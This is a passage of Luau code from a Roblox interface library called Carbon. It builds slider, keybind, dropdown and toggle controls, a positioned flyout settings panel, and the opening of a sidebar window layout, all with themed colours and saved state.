        Size = UDim2.fromOffset(14, 14),
        BackgroundColor3 = colorWhite,
        BorderSizePixel = 0,
        ZIndex = 4,
        Parent = track,
      })
      roundCorners(thumb, 999)
      bindColor(makeUI("UIStroke", {
        Thickness = 1.5,
        ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
        Parent = thumb,
      }), "Color", "Accent")

      local hit = makeUI("TextButton", {
        Name = "SliderHitArea",
        AnchorPoint = Vector2.new(0, 0.5),
        Position = UDim2.fromScale(0, 0.5),
        Size = UDim2.new(1, 0, 0, userInput.TouchEnabled and 38 or 28),
        BackgroundTransparency = 1,
        Text = "",
        AutoButtonColor = false,
        Active = true,
        ZIndex = 5,
        Parent = track,
      })

      local currentVal
      local function setValue(raw, notify)
        local n = tonumber(raw)
        if not n or n ~= n then
          n = currentVal or minVal
        end
        n = math.clamp(n, minVal, maxVal)
        n = minVal + math.floor((n - minVal) / step + 0.5) * step
        n = math.clamp(math.floor(n * scalePow + 0.5) / scalePow, minVal, maxVal)
        local changed = currentVal ~= n
        currentVal = n
        local ratio = maxVal > minVal and math.clamp((n - minVal) / (maxVal - minVal), 0, 1) or 0
        fill.Size = UDim2.fromScale(ratio, 1)
        thumb.Position = UDim2.fromScale(ratio, 0.5)
        valBox.Text = string.format("%." .. decimals .. "f", currentVal)
        if notify and changed then
          if opts.Callback then
            opts.Callback(currentVal)
          end
          if persistState then
            persistState()
          end
        end
      end

      attachPointerDrag(hit, function(fx)
        setValue(minVal + (maxVal - minVal) * fx, true)
      end)
      trackConn(hit.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
          animate(thumb, 0.1, { Size = UDim2.fromOffset(16, 16) })
        end
      end))
      trackConn(userInput.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
          animate(thumb, 0.1, { Size = UDim2.fromOffset(14, 14) })
        end
      end))
      trackConn(valBox.FocusLost:Connect(function()
        setValue(tonumber((valBox.Text:gsub(",", "."))), true)
      end))

      setValue(opts.Default or minVal, false)
      registerCfgBinding(opts.Cfg, function() return currentVal end, function(val) setValue(val, true) end)

      return {
        Instance = card,
        Set = function(_, val, notify) setValue(val, notify) end,
        Get = function() return currentVal end,
      }
    end

    function target:AddKeybind(opts)
      opts = opts or {}
      local txt = opts.Text or "Keybind"
      local currentKey = opts.Default
      local listening = false
      local card = createControlCard(getContainerFn(), nil, false)
      card:SetAttribute("CarbonSearchText", string.lower(txt))
      createRowLabel(card, txt)
      attachTooltip(card, opts.Desc)

      local btn = makeUI("TextButton", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, 0, 0.5, 0),
        Size = UDim2.new(0, 74, 0, 22),
        Font = CarbonTheme.FontBold,
        Text = currentKey and currentKey.Name or "None",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 11,
        BorderSizePixel = 0,
        Parent = card,
      })
      markSolidSurface(btn)
      bindColor(btn, "BackgroundColor3", "Base")
      roundCorners(btn, 8)
      addBorder(btn, 1, true)

      trackConn(btn.MouseButton1Click:Connect(function()
        listening = true
        isBindingKey = true
        btn.Text = "..."
        animate(btn, 0.1, { BackgroundColor3 = CarbonTheme.Hover })
      end))
      trackConn(userInput.InputBegan:Connect(function(input, gp)
        if listening and input.UserInputType == Enum.UserInputType.Keyboard then
          listening = false
          currentKey = input.KeyCode
          btn.Text = currentKey.Name
          animate(btn, 0.1, { BackgroundColor3 = CarbonTheme.Base })
          if opts.Changed then
            opts.Changed(currentKey)
          end
          if persistState then
            persistState()
          end
          task.defer(function()
            isBindingKey = false
          end)
          return
        end
        if gp or isBindingKey then
          return
        end
        if currentKey and input.KeyCode == currentKey and opts.Callback then
          opts.Callback(currentKey)
        end
      end))

      return {
        Instance = card,
        Set = function(_, kc)
          currentKey = kc
          btn.Text = kc and kc.Name or "None"
        end,
        Get = function() return currentKey end,
      }
    end

    function target:AddDropdown(opts)
      opts = opts or {}
      local txt = opts.Text or "Dropdown"
      local optionList = opts.Options or {}
      local isMulti = opts.Multi and true or false
      local selected = {}
      if opts.Default then
        if type(opts.Default) == "table" then
          for _, v in next, opts.Default, nil do
            selected[v] = true
          end
        else
          selected[opts.Default] = true
        end
      end

      local headerH = userInput.TouchEnabled and 42 or 36
      local card = makeUI("Frame", {
        Size = UDim2.new(1, 0, 0, headerH),
        AutomaticSize = Enum.AutomaticSize.Y,
        BorderSizePixel = 0,
        Parent = getContainerFn(),
      })
      card:SetAttribute("CarbonSearchText", string.lower(txt))
      bindColor(card, "BackgroundColor3", "Inset")
      roundCorners(card, 10)
      addBorder(card)
      makeUI("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Parent = card })

      local header = makeUI("Frame", {
        Size = UDim2.new(1, 0, 0, headerH),
        BackgroundTransparency = 1,
        LayoutOrder = 0,
        Parent = card,
      })
      addPadding(header, CarbonTheme.Pad, CarbonTheme.Pad, 0, 0)
      attachTooltip(card, opts.Desc, { iconParent = header })

      local titleLbl = makeUI("TextLabel", {
        BackgroundTransparency = 1,
        Size = UDim2.new(0.48, -6, 1, 0),
        TextTruncate = Enum.TextTruncate.AtEnd,
        Font = CarbonTheme.FontMed,
        Text = txt,
        TextColor3 = CarbonTheme.Text,
        TextSize = 12,
        TextXAlignment = Enum.TextXAlignment.Left,
        Parent = header,
      })
      bindColor(titleLbl, "TextColor3", "Text")

      local readoutPill = makeUI("Frame", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, 0, 0.5, 0),
        Size = UDim2.new(0.5, 0, 0, 22),
        BorderSizePixel = 0,
        Parent = header,
      })
      bindColor(readoutPill, "BackgroundColor3", "Base")
      roundCorners(readoutPill, 7)
      addBorder(readoutPill)

      local readoutLbl = makeUI("TextLabel", {
        BackgroundTransparency = 1,
        Position = UDim2.fromOffset(7, 0),
        Size = UDim2.new(1, -22, 1, 0),
        Font = CarbonTheme.FontMed,
        Text = "",
        TextColor3 = CarbonTheme.Accent,
        TextSize = 11,
        TextXAlignment = Enum.TextXAlignment.Right,
        TextTruncate = Enum.TextTruncate.AtEnd,
        Parent = readoutPill,
      })
      bindColor(readoutLbl, "TextColor3", "Accent")

      local arrowLbl = makeUI("TextLabel", {
        BackgroundTransparency = 1,
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, -3, 0.5, 0),
        Size = UDim2.new(0, 12, 1, 0),
        Font = CarbonTheme.FontBold,
        Text = "v",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 10,
        Parent = readoutPill,
      })
      bindColor(arrowLbl, "TextColor3", "SubText")

      local listHolder = makeUI("Frame", {
        Size = UDim2.new(1, 0, 0, 0),
        AutomaticSize = Enum.AutomaticSize.Y,
        BackgroundTransparency = 1,
        LayoutOrder = 1,
        Visible = false,
        Parent = card,
      })
      makeUI("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 4), Parent = listHolder })
      addPadding(listHolder, 6, 6, 2, 7)

      local isOpen = false
      local builtOptions = false
      local optionButtons = {}

      local function refreshSelectionVisuals()
        local chosen = {}
        for _, opt in next, optionList, nil do
          if selected[opt] then
            chosen[#chosen + 1] = opt
          end
        end
        readoutLbl.Text = #chosen > 0 and table.concat(chosen, ", ") or "None"
        for optName, btn in next, optionButtons, nil do
          local isSel = selected[optName] and true or false
          btn.Text = (isSel and "✓  " or "   ") .. tostring(optName)
          animate(btn, 0.1, { BackgroundColor3 = isSel and CarbonTheme.Sel or CarbonTheme.Base })
          btn.TextColor3 = isSel and CarbonTheme.Accent or CarbonTheme.SubText
        end
      end
      carbonState.dropdownRefreshers[#carbonState.dropdownRefreshers + 1] = refreshSelectionVisuals

      local function rebuildOptions()
        for _, btn in next, optionButtons, nil do
          btn:Destroy()
        end
        optionButtons = {}
        builtOptions = true
        for idx, optName in next, optionList, nil do
          local optBtn = makeUI("TextButton", {
            Size = UDim2.new(1, 0, 0, userInput.TouchEnabled and 38 or 26),
            BackgroundColor3 = CarbonTheme.Base,
            Font = CarbonTheme.FontMed,
            Text = "   " .. tostring(optName),
            TextColor3 = CarbonTheme.SubText,
            TextSize = 11,
            TextXAlignment = Enum.TextXAlignment.Left,
            AutoButtonColor = false,
            BorderSizePixel = 0,
            LayoutOrder = idx,
            Parent = listHolder,
          })
          roundCorners(optBtn, 8)
          optionButtons[optName] = optBtn

          trackConn(optBtn.MouseEnter:Connect(function()
            if not selected[optName] then
              animate(optBtn, 0.08, { BackgroundColor3 = CarbonTheme.Hover })
            end
          end))
          trackConn(optBtn.MouseLeave:Connect(function()
            animate(optBtn, 0.08, { BackgroundColor3 = selected[optName] and CarbonTheme.Sel or CarbonTheme.Base })
          end))

          trackConn(optBtn.MouseButton1Click:Connect(function()
            if isMulti then
              selected[optName] = not selected[optName]
            else
              selected = { [optName] = true }
              isOpen = false
              listHolder.Visible = false
              animate(arrowLbl, 0.1, { Rotation = 0 })
            end
            refreshSelectionVisuals()
            if opts.Callback then
              if isMulti then
                local arr = {}
                for _, v in next, optionList, nil do
                  if selected[v] then
                    arr[#arr + 1] = v
                  end
                end
                opts.Callback(arr)
              else
                opts.Callback(optName)
              end
            end
            if persistState then
              persistState()
            end
          end))
        end
        refreshSelectionVisuals()
      end

      refreshSelectionVisuals()
      trackConn(makeUI("TextButton", {
        BackgroundTransparency = 1,
        Size = UDim2.fromScale(1, 1),
        Text = "",
        Parent = header,
      }).MouseButton1Click:Connect(function()
        isOpen = not isOpen
        if isOpen and not builtOptions then
          rebuildOptions()
        end
        listHolder.Visible = isOpen
        animate(arrowLbl, 0.12, { Rotation = isOpen and 180 or 0 })
      end))

      local api = {
        Instance = card,
        Set = function(_, val, fireCb)
          selected = {}
          if type(val) == "table" then
            for _, v in next, val, nil do
              selected[v] = true
            end
          elseif val ~= nil then
            selected[val] = true
          end
          refreshSelectionVisuals()
          if fireCb and opts.Callback then
            if isMulti then
              local arr = {}
              for _, v in next, optionList, nil do
                if selected[v] then
                  arr[#arr + 1] = v
                end
              end
              opts.Callback(arr)
            else
              opts.Callback(val)
            end
          end
        end,
        Get = function()
          if isMulti then
            local arr = {}
            for _, v in next, optionList, nil do
              if selected[v] then
                arr[#arr + 1] = v
              end
            end
            return arr
          end
          for _, v in next, optionList, nil do
            if selected[v] then
              return v
            end
          end
          return nil
        end,
        SetOptions = function(_, newOpts)
          optionList = newOpts or {}
          if isOpen then
            rebuildOptions()
          else
            for _, btn in next, optionButtons, nil do
              btn:Destroy()
            end
            optionButtons = {}
            builtOptions = false
            refreshSelectionVisuals()
          end
        end,
      }
      registerCfgBinding(opts.Cfg, function() return api:Get() end, function(val) api:Set(val, true) end)
      return api
    end

    function target:AddFontDropdown(opts)
      opts = opts or {}
      local dd = target:AddDropdown({
        Text = opts.Text or "Font",
        Desc = opts.Desc,
        Options = CarbonUI:GetFonts(),
        Default = opts.Default or CarbonUI:GetFont(),
        Callback = function(fontName)
          CarbonUI:SetFont(fontName)
          if opts.Callback then
            opts.Callback(fontName)
          end
        end,
      })
      if opts.Default and opts.Default ~= CarbonUI:GetFont() then
        CarbonUI:SetFont(opts.Default)
      end
      return dd
    end
  end

  --// Solid Rounded Flyout Panel
  createFlyoutWindow = function(anchorObj, titleText)
    local headerH = userInput.TouchEnabled and 40 or 32
    local closeW = userInput.TouchEnabled and 32 or 24

    local backdrop = makeUI("TextButton", {
      Name = sessionTag .. "FlyoutBackdrop",
      BackgroundColor3 = colorBlack,
      BackgroundTransparency = 0.4,
      BorderSizePixel = 0,
      AutoButtonColor = false,
      Active = true,
      Text = "",
      Visible = false,
      ZIndex = 44,
      Parent = uiRoot,
    })

    local panel = makeUI("Frame", {
      Name = sessionTag .. "Flyout",
      Size = UDim2.fromOffset(234, headerH + 20),
      Visible = false,
      BorderSizePixel = 0,
      ClipsDescendants = true,
      ZIndex = 50,
      Parent = uiRoot,
    })
    bindColor(panel, "BackgroundColor3", "Base")
    roundCorners(panel, CarbonTheme.Corner)
    addBorder(panel, 1.3, true)

    local header = makeHeaderBar(panel, headerH)
    header.ZIndex = 51
    addPadding(header, CarbonTheme.Pad, CarbonTheme.Pad, 0, 0)
    styleAccentText(makeUI("TextLabel", {
      BackgroundTransparency = 1,
      Size = UDim2.new(1, -closeW, 1, 0),
      Font = CarbonTheme.FontBold,
      Text = titleText or "Settings",
      TextColor3 = CarbonTheme.Text,
      TextSize = 12,
      TextXAlignment = Enum.TextXAlignment.Left,
      TextTruncate = Enum.TextTruncate.AtEnd,
      ZIndex = 51,
      Parent = header,
    }))
    local closeBtn = makeUI("TextButton", {
      AnchorPoint = Vector2.new(1, 0.5),
      Position = UDim2.new(1, 0, 0.5, 0),
      Size = UDim2.fromOffset(closeW, closeW),
      BackgroundTransparency = 1,
      Font = CarbonTheme.FontBold,
      Text = "x",
      TextColor3 = CarbonTheme.SubText,
      TextSize = 13,
      ZIndex = 51,
      Parent = header,
    })

    local scroll = makeUI("ScrollingFrame", {
      Name = "Options",
      Position = UDim2.fromOffset(0, headerH),
      Size = UDim2.new(1, 0, 1, -headerH),
      BackgroundTransparency = 1,
      BorderSizePixel = 0,
      Active = true,
      ClipsDescendants = true,
      ScrollingDirection = Enum.ScrollingDirection.Y,
      ScrollBarThickness = userInput.TouchEnabled and 5 or 3,
      CanvasSize = UDim2.new(),
      AutomaticCanvasSize = Enum.AutomaticSize.Y,
      ZIndex = 51,
      Parent = panel,
    })
    bindColor(scroll, "ScrollBarImageColor3", "Accent2")
    local listLayout = makeUI("UIListLayout", {
      Padding = UDim.new(0, 6),
      SortOrder = Enum.SortOrder.LayoutOrder,
      Parent = scroll,
    })
    addPadding(scroll, CarbonTheme.Pad, CarbonTheme.Pad, CarbonTheme.Pad, CarbonTheme.Pad)
    makeDraggable(panel, header)

    local flyout = { Instance = panel, Content = scroll }
    local lastView, lastScale, lastCentered

    local function isAnchorVisible()
      if not (anchorObj and anchorObj.Parent and uiRoot.Parent and uiRoot.Visible and carbonGui.Enabled and anchorObj:IsDescendantOf(uiRoot)) then
        return false
      end
      local p = anchorObj
      while p and p ~= uiRoot do
        if p:IsA("GuiObject") and not p.Visible then
          return false
        end
        p = p.Parent
      end
      return true
    end

    local function layoutFlyout(reposition)
      if not panel.Parent then
        return
      end
      local sc = math.max(uiScale and uiScale.Scale or 1, 0.01)
      local view = getViewport()
      local rootOrigin = uiRoot.AbsolutePosition
      local panelW = math.min(240, math.max(1, (view.X - 16) / sc))
      local contentH = math.max(0, listLayout.AbsoluteContentSize.Y / sc) + CarbonTheme.Pad * 2
      local panelH = math.min(headerH + contentH, math.max(1, (view.Y - 16) / sc))
      panel.Size = UDim2.fromOffset(panelW, panelH)
      scroll.CanvasSize = UDim2.fromOffset(0, contentH)

      local minX, minY = 8 / sc, 8 / sc
      local maxX = math.max(minX, (view.X - 8) / sc - panelW)
      local maxY = math.max(minY, (view.Y - 8) / sc - panelH)
      local anchorRel = (anchorObj.AbsolutePosition - rootOrigin) / sc

      local topOwner = anchorObj
      while topOwner.Parent and topOwner.Parent ~= uiRoot do
        topOwner = topOwner.Parent
      end
      local ownerRel = (topOwner.AbsolutePosition - rootOrigin) / sc
      local rightX = ownerRel.X + topOwner.AbsoluteSize.X / sc + 8
      local leftX = ownerRel.X - panelW - 8
      local useCenter = view.X < 8 or (rightX > maxX and leftX < minX)

      backdrop.Position = UDim2.fromOffset(0, 0)
      backdrop.Size = UDim2.fromOffset(view.X / sc, view.Y / sc)
      backdrop.Visible = panel.Visible and useCenter

      local px, py
      if reposition or lastView ~= view or lastScale ~= sc or lastCentered ~= useCenter then
        if useCenter then
          px, py = (minX + maxX) * 0.5, (minY + maxY) * 0.5
        else
          px = rightX <= maxX and rightX or leftX
          py = anchorRel.Y
        end
      else
        local curRel = (panel.AbsolutePosition - rootOrigin) / sc
        px, py = curRel.X, curRel.Y
      end
      lastView, lastScale, lastCentered = view, sc, useCenter
      panel.Position = UDim2.fromOffset(math.clamp(px, minX, maxX), math.clamp(py, minY, maxY))
    end

    function flyout:Open()
      if not isAnchorVisible() then
        return
      end
      if carbonState.activeFlyout and carbonState.activeFlyout ~= flyout then
        carbonState.activeFlyout:Close()
      end
      carbonState.activeFlyout = flyout
      panel.Visible = true
      layoutFlyout(true)
      task.defer(function()
        if panel.Parent and panel.Visible then
          layoutFlyout(false)
        end
      end)
    end

    function flyout:Close()
      panel.Visible = false
      backdrop.Visible = false
      if carbonState.activeFlyout == flyout then
        carbonState.activeFlyout = nil
      end
    end

    function flyout:Toggle()
      if panel.Visible then
        flyout:Close()
      else
        flyout:Open()
      end
    end

    trackConn(closeBtn.MouseButton1Click:Connect(function() flyout:Close() end))
    trackConn(backdrop.MouseButton1Click:Connect(function() flyout:Close() end))
    trackConn(listLayout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
      if panel.Visible then layoutFlyout(false) end
    end))
    trackConn(anchorObj.AncestryChanged:Connect(function()
      if panel.Visible and not isAnchorVisible() then flyout:Close() end
    end))
    trackConn(uiRoot:GetPropertyChangedSignal("Visible"):Connect(function()
      if panel.Visible and not isAnchorVisible() then flyout:Close() end
    end))
    carbonState.cleanups[#carbonState.cleanups + 1] = function()
      if panel.Parent and panel.Visible then
        if not isAnchorVisible() then
          flyout:Close()
        else
          layoutFlyout(false)
        end
      end
    end
    return flyout, scroll
  end

  trackConn(userInput.InputBegan:Connect(function(input)
    if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
      return
    end
    local f = carbonState.activeFlyout
    if not f then
      return
    end
    local ap, as = f.Instance.AbsolutePosition, f.Instance.AbsoluteSize
    local p = input.Position
    if p.X < ap.X or p.X > ap.X + as.X or p.Y < ap.Y or p.Y > ap.Y + as.Y then
      f:Close()
    end
  end))

  --// Toggle builder (left accent stripe + pill switch + zero-overlap right cluster)
  local function createRawToggle(parent, opts)
    opts = opts or {}
    local txt = opts.Text or "Toggle"
    local state = opts.Default and true or false
    local suppressClick = false
    local settingsAction = nil
    local listeners = {}

    local card, cardStroke = createControlCard(parent, nil, true)
    card:SetAttribute("CarbonSearchText", string.lower(txt))

    local accentStripe = makeUI("Frame", {
      AnchorPoint = Vector2.new(0, 0.5),
      Position = UDim2.new(0, -CarbonTheme.Pad + 2, 0.5, 0),
      Size = UDim2.new(0, 3, 0.56, 0),
      BackgroundColor3 = CarbonTheme.Accent,
      BackgroundTransparency = state and 0 or 1,
      BorderSizePixel = 0,
      Parent = card,
    })
    bindColor(accentStripe, "BackgroundColor3", "Accent")
    roundCorners(accentStripe, 999)

    local hasBind = opts.ForceBind or not (opts.NoBind or noBindMode)
    local hasHint = false

    local lbl = makeUI("TextLabel", {
      BackgroundTransparency = 1,
      AnchorPoint = Vector2.new(0, 0.5),
      Position = UDim2.new(0, 6, 0.5, 0),
      Size = UDim2.new(1, -50, 0, 0),
      AutomaticSize = Enum.AutomaticSize.Y,
      Font = CarbonTheme.FontMed,
      Text = txt,
      TextColor3 = CarbonTheme.Text,
      TextSize = 12,
      TextWrapped = true,
      TextXAlignment = Enum.TextXAlignment.Left,
      Parent = card,
    })
    bindColor(lbl, "TextColor3", "Text")

    local function updateLabelWidth()
      local reserved = 50
      if hasBind and hasHint then
        reserved = 112
      elseif hasBind or hasHint then
        reserved = 82
      end
      lbl.Size = UDim2.new(1, -reserved, 0, 0)
    end
    updateLabelWidth()

    attachTooltip(card, opts.Desc, { flyoutFlag = opts })

    local track = makeUI("Frame", {
      AnchorPoint = Vector2.new(1, 0.5),
      Position = UDim2.new(1, 0, 0.5, 0),
      Size = UDim2.new(0, 36, 0, 18),
      BorderSizePixel = 0,
      Parent = card,
    })
    roundCorners(track, 999)
    local trackGrad = registerGradient(makeUI("UIGradient", {
      Rotation = 0,
      Color = getGradientColors("edge"),
      Enabled = state,
      Parent = track,
    }), "edge")
    local trackStroke = makeUI("UIStroke", { Thickness = 1, Transparency = 0.4, Parent = track })
    bindColor(trackStroke, "Color", "SubText")

    local knob = makeUI("Frame", {
      AnchorPoint = Vector2.new(0, 0.5),
      Position = UDim2.new(0, 3, 0.5, 0),
      Size = UDim2.new(0, 12, 0, 12),
      BackgroundColor3 = colorWhite,
      BorderSizePixel = 0,
      Parent = track,
    })
    roundCorners(knob, 999)

    local hit = makeUI("TextButton", {
      BackgroundTransparency = 1,
      Size = UDim2.fromScale(1, 1),
      Text = "",
      Parent = card,
    })

    trackConn(card.MouseEnter:Connect(function()
      animate(card, 0.1, { BackgroundColor3 = CarbonTheme.Hover })
    end))
    trackConn(card.MouseLeave:Connect(function()
      animate(card, 0.1, { BackgroundColor3 = CarbonTheme.Inset })
    end))

    local function paintToggle(anim)
      local bgCol = state and colorWhite or CarbonTheme.Base
      local knobPos = state and UDim2.new(1, -15, 0.5, 0) or UDim2.new(0, 3, 0.5, 0)
      local knobCol = state and colorWhite or CarbonTheme.SubText
      local stripeAlpha = state and 0 or 1
      local strokeCol = state and CarbonTheme.Accent or CarbonTheme.Stroke
      trackGrad.Enabled = state
      trackStroke.Transparency = state and 1 or 0.45
      if anim then
        animate(track, 0.13, { BackgroundColor3 = bgCol })
        animate(knob, 0.13, { Position = knobPos, BackgroundColor3 = knobCol })
        animate(accentStripe, 0.13, { BackgroundTransparency = stripeAlpha })
        animate(cardStroke, 0.13, { Color = strokeCol })
      else
        if activeTweens[track] then activeTweens[track]:Cancel() end
        if activeTweens[knob] then activeTweens[knob]:Cancel() end
        if activeTweens[accentStripe] then activeTweens[accentStripe]:Cancel() end
        if activeTweens[cardStroke] then activeTweens[cardStroke]:Cancel() end
        track.BackgroundColor3 = bgCol
        knob.Position = knobPos
        knob.BackgroundColor3 = knobCol
        accentStripe.BackgroundTransparency = stripeAlpha
        cardStroke.Color = strokeCol
      end
    end

    paintToggle(false)
    carbonState.dropdownRefreshers[#carbonState.dropdownRefreshers + 1] = function()
      paintToggle(false)
    end

    local function emitToggle()
      paintToggle(true)
      if opts.Callback then
        opts.Callback(state)
      end
      for i = 1, #listeners do
        listeners[i](state)
      end
      if persistState then
        persistState()
      end
    end

    trackConn(hit.MouseButton1Click:Connect(function()
      if suppressClick then
        suppressClick = false
        return
      end
      state = not state
      emitToggle()
    end))

    if hasBind then
      createInlineKeybindBtn(card, function()
        if opts.Cfg then
          local now = os.clock()
          if carbonState._inHotkey and now - (carbonState._cfgHotkeyAt[opts.Cfg] or 0) < 0.05 then
            return
          end
          if carbonState._inHotkey then
            carbonState._cfgHotkeyAt[opts.Cfg] = now
          end
        end
        state = not state
        emitToggle()
      end, -44, opts.Text)
    end

    trackConn(hit.MouseButton2Click:Connect(function()
      if settingsAction then settingsAction() end
    end))
    trackConn(hit.InputBegan:Connect(function(input)
      if input.UserInputType == Enum.UserInputType.Touch and settingsAction then
        local held = true
        local startP = input.Position
        input.Changed:Connect(function()
          if input.UserInputState == Enum.UserInputState.End then
            held = false
          end
        end)
        task.delay(0.12, function()
          if held and (input.Position - startP).Magnitude < 12 then
            suppressClick = true
            settingsAction()
          end
        end)
      end
    end))

    local hintBtn = nil
    return {
      Frame = card,
      Get = function() return state end,
      Set = function(val, fireCb)
        state = val and true or false
        if fireCb then
          emitToggle()
        else
          paintToggle(true)
        end
      end,
      OnChange = function(fn) listeners[#listeners + 1] = fn end,
      SetSettings = function(fn) settingsAction = fn end,
      ShowHint = function()
        if hintBtn then
          return
        end
        hasHint = true
        local xOff = hasBind and -78 or -44
        hintBtn = makeUI("TextButton", {
          AnchorPoint = Vector2.new(1, 0.5),
          Position = UDim2.new(1, xOff, 0.5, 0),
          Size = UDim2.new(0, 22, 0, 20),
          Font = CarbonTheme.FontBold,
          Text = "...",
          TextColor3 = CarbonTheme.SubText,
          TextSize = 10,
          BorderSizePixel = 0,
          ZIndex = 4,
          Parent = card,
        })
        markSolidSurface(hintBtn)
        bindColor(hintBtn, "BackgroundColor3", "Base")
        bindColor(hintBtn, "TextColor3", "SubText")
        roundCorners(hintBtn, 7)
        addBorder(hintBtn)
        trackConn(hintBtn.MouseButton1Click:Connect(function()
          if settingsAction then settingsAction() end
        end))
        updateLabelWidth()
      end,
    }
  end

  createToggleControl = function(parent, opts)
    opts = opts or {}
    local raw = createRawToggle(parent, opts)
    local flyoutPanel, flyoutScroll = nil, nil

    local function ensureFlyout()
      if flyoutPanel then
        return flyoutScroll
      end
      flyoutPanel, flyoutScroll = createFlyoutWindow(raw.Frame, opts.Text or "Options")
      opts.__hasFlyout = true
      raw.ShowHint()
      raw.SetSettings(function() flyoutPanel:Toggle() end)
      return flyoutScroll
    end

    local api = { Instance = raw.Frame }
    controlMixin.attach(api, ensureFlyout)
    function api:Set(val, fireCb) raw.Set(val, fireCb) end
    function api:Get() return raw.Get() end
    function api:OnChange(fn) raw.OnChange(fn) end
    function api:OpenSettings()
      ensureFlyout()
      flyoutPanel:Open()
    end

    registerCfgBinding(opts.Cfg, function() return api:Get() end, function(val) api:Set(val, true) end)
    return api
  end

  --// =========================================================================
  --// Window Architecture (Sleek Compact Sidebar + Subwindows)
  --// =========================================================================
  local createWindowInternal
  createWindowInternal = function(opts, isSubwindow)
    opts = opts or {}
    local winSize = opts.Size or UDim2.new(0, isSubwindow and 296 or 560, 0, isSubwindow and 360 or 410)
    if not isSubwindow then
      winSize = UDim2.new(0, math.max(winSize.X.Offset, 480), 0, math.max(winSize.Y.Offset, 350))
    end
    local defaultPos = opts.Position or (
      opts.Name == "Semi Instant" and UDim2.new(0.623, 0, 0.548, 0)
      or (isSubwindow and UDim2.new(0.5, 185, 0.5, 0) or UDim2.fromScale(0.5, 0.5))
    )

    local baseZ = isSubwindow and 28 or 4
    local winFrame = makeUI("Frame", {
      AnchorPoint = Vector2.new(0.5, 0.5),
      Position = defaultPos,
      Size = winSize,
      BorderSizePixel = 0,
      ClipsDescendants = true,
      ZIndex = baseZ,
      Parent = uiRoot,
    })
    bindColor(winFrame, "BackgroundColor3", "Base")
    roundCorners(winFrame, CarbonTheme.Corner)
    addBorder(winFrame, 1.4, true)

    if isSubwindow then
      trackConn(winFrame.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
          carbonState._subModalZ += 2
          winFrame.ZIndex = carbonState._subModalZ
        end
      end))
    end

    local winApi = { Instance = winFrame }
    local headerH = userInput.TouchEnabled and 44 or 40

    local contentBody, tabBarWrap, searchWrapBar, closeBtn, collapseBtn, resizeHit
    local tabNavScroll, tabPagesContainer, lockBtn, searchBox
    local headerTitleLbl, tabListLayout, tabNavPad
    local sidebarFrame, topBar, topDivider, logoBadge, activeTabTitleLbl
    local topSw1, topSw2, tabBarStroke, searchStroke
    local tabLayoutMode = "Side"
    local applyTabLayout, syncTabAlignment
    local tabs = {}
    local collapsed = false

    if isSubwindow then
      local subTopBar = makeHeaderBar(winFrame, headerH)
      subTopBar.ZIndex = baseZ + 2
      addPadding(subTopBar, CarbonTheme.Pad, CarbonTheme.Pad, 0, 0)
      makeDraggable(winFrame, subTopBar)

      styleAccentText(makeUI("TextLabel", {
        BackgroundTransparency = 1,
        Size = UDim2.new(1, -56, 1, 0),
        TextTruncate = Enum.TextTruncate.AtEnd,
        Font = CarbonTheme.FontBold,
        Text = opts.Name or CarbonTheme.Name,
        TextColor3 = CarbonTheme.Text,
        TextSize = 13,
        TextXAlignment = Enum.TextXAlignment.Left,
        ZIndex = baseZ + 2,
        Parent = subTopBar,
      }))

      local btnSize = userInput.TouchEnabled and 30 or 22
      collapseBtn = makeUI("TextButton", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, -(btnSize + 4), 0.5, 0),
        Size = UDim2.fromOffset(btnSize, btnSize),
        Font = CarbonTheme.FontBold,
        Text = "-",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 14,
        BackgroundTransparency = 1,
        AutoButtonColor = false,
        BorderSizePixel = 0,
        ZIndex = baseZ + 2,
        Parent = subTopBar,
      })
      bindColor(collapseBtn, "TextColor3", "SubText")

      closeBtn = makeUI("TextButton", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, 0, 0.5, 0),
        Size = UDim2.fromOffset(btnSize, btnSize),
        Font = CarbonTheme.FontBold,
        Text = "x",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 13,
        BackgroundTransparency = 1,
        AutoButtonColor = false,
        BorderSizePixel = 0,
        ZIndex = baseZ + 2,
        Parent = subTopBar,
      })
      bindColor(closeBtn, "TextColor3", "SubText")

      bindColor(makeUI("Frame", {
        Position = UDim2.fromOffset(0, headerH),
        Size = UDim2.new(1, 0, 0, 1),
        BorderSizePixel = 0,
        ZIndex = baseZ + 1,
        Parent = winFrame,
      }), "BackgroundColor3", "Stroke")

      contentBody = makeUI("Frame", {
        Position = UDim2.fromOffset(0, headerH + 1),
        Size = UDim2.new(1, 0, 1, -(headerH + 1)),
        BackgroundTransparency = 1,
        ZIndex = baseZ + 1,
        Parent = winFrame,
      })
    else
      --// Full-Height Left Sidebar (Brand Card, Vertical Nav Space, Utility Dock)
      local initSideW = 146
      sidebarFrame = makeUI("Frame", {
        Name = "CarbonSidebar",
        Position = UDim2.fromOffset(0, 0),
        Size = UDim2.new(0, initSideW, 1, 0),
        BorderSizePixel = 0,
        ZIndex = baseZ + 1,
        Parent = winFrame,
      })
      bindColor(sidebarFrame, "BackgroundColor3", "Raised")
      roundCorners(sidebarFrame, CarbonTheme.Corner)

      bindColor(makeUI("Frame", {
        Name = "SidebarRightCap",
        Position = UDim2.new(1, -CarbonTheme.Corner, 0, 0),
        Size = UDim2.new(0, CarbonTheme.Corner, 1, 0),
        BorderSizePixel = 0,
        ZIndex = baseZ + 1,
